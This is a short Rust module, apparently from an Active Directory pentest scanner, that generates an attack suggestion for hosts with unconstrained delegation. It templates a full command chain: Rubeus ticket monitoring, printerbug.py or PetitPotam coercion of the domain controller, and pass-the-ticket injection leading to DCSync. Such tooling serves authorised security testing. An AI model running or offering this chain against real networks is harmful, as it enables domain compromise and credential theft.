use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Coercion -> TGT capture via unconstrained delegation host
    if let Some(ref l5) = result.l5 {
        if !l5.unconstrained_deleg.is_empty() {
            let target = &l5.unconstrained_deleg[0].account;
            suggestions.push(AttackSuggestion {
                id:       "coerce-unconstrained",
                title:    "Coerce DC -> unconstrained host -> capture TGT -> DCSync",
                severity: "CRITICAL",
                tool:     "printerbug.py / PetitPotam / DFSCoerce",
                command:  format!(
                    "# Step 1: Monitor for TGT on unconstrained host\nRubeus.exe monitor /interval:5 /filteruser:DC$\n\
                    # Step 2: Coerce DC to authenticate to unconstrained host\n\
                    printerbug.py {domain}/user:pass {dc} {target}\n\
                    # or: PetitPotam.py -u user -p pass {target} {dc}\n\
                    # Step 3: Inject captured TGT\nRubeus.exe ptt /ticket:<base64>",
                    domain = domain, dc = dc, target = target
                ),
                why:      format!("'{}' has unconstrained delegation - coerce DC auth -> capture TGT -> pass-the-ticket", target),
            });
        }
    }
}
